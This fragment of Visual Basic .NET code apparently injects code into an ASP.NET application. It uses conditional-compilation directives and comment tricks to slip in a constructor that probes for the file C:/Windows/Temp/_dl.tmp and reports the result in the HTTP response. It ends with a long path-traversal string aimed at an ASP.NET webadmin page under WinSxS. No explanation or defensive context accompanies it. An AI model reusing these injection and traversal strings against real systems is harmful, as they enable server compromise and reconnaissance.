:",1)
#If P=0
End Sub
Shared Sub New
Dim f="C:"&Chr(47)&"Windows"&Chr(47)&"Temp"&Chr(47)&"_dl.tmp"
Dim r=HttpContext.Current.Response
Dim found=Dir(f)
If found <> "" Then
r.Write("SZ=1")
Else
r.Write("SZ=0")
End If
r.End
End Sub'/
Sub R(__ctrl)
#Const P=1
#EndIf
'8e1f4c02/.../.../.../.../.../.../.../.../Windows/WinSxS/arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9/default.aspx/sssssssssssssssssssssssssssssssssssssssssss/..
